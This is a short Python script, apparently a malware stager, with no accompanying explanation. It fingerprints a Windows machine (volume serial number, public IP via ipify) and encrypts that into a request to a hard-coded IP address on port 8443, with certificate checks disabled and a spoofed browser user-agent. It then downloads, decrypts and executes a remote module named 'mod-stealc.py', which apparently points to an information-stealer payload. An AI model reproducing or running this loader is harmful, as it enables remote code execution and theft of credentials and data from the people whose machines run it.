import urllib.request, base64, ssl, hashlib, time, random
def jmaeuwm(pw): return hashlib.pbkdf2_hmac('sha256', pw.encode(), b'\xc2NZ\xa4x\xc8\xc0*i\xc3\xbb\xf1\xc7e_\xc9', 4096, 32)
def xicguv(data, key):
    out = bytearray(len(data)); i = 0; n = 0
    while i < len(data):
        blk = hashlib.sha256(key + n.to_bytes(8, 'little')).digest()
        end = min(i + 32, len(data))
        for j in range(end - i): out[i + j] = data[i + j] ^ blk[j]
        i = end; n += 1
    return bytes(out)
import ctypes
def bmwpz():
    v = ctypes.c_ulong(0)
    ctypes.windll.kernel32.GetVolumeInformationW('C:' + chr(92) + chr(92), None, 0, ctypes.byref(v), None, None, None, None)
    return v.value
def _myip():
    return urllib.request.urlopen("https://api.ipify.org", timeout=6).read().decode()
def _fetch(name):
    key = jmaeuwm('hFihRjYbJK7tirvct264')
    v = bmwpz()
    n = random.getrandbits(64)
    myip = ""
    try: myip = _myip()
    except Exception: pass
    spec = (name + '|v=%d|n=%d|ip=%s' % (v, n, myip)).encode()
    enc = base64.b64encode(xicguv(spec, key)).decode()
    url = 'https://80.87.206.55:8443/dhcwhdowvvj/' + enc
    req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36 Edg/129.0.0.0',
        'Accept': 'text/html,application/xhtml+xml'})
    req.add_header('Authorization', 'Basic ' + base64.b64encode(('op' + ':' + 'hFihRjYbJK7tirvct264').encode()).decode())
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    skey = hashlib.sha256(key + ('|%d|%d' % (v, n)).encode()).digest()
    return xicguv(urllib.request.urlopen(req, context=ctx, timeout=30).read(), skey)
cqqktie = 'zGm2zZIucFRQ'
time.sleep(random.uniform(0.5, 3.9))
_code = _fetch('mod-stealc.py').decode('utf-8')
_ns = dict(globals())
exec(compile(_code, '<i>', 'exec'), _ns)
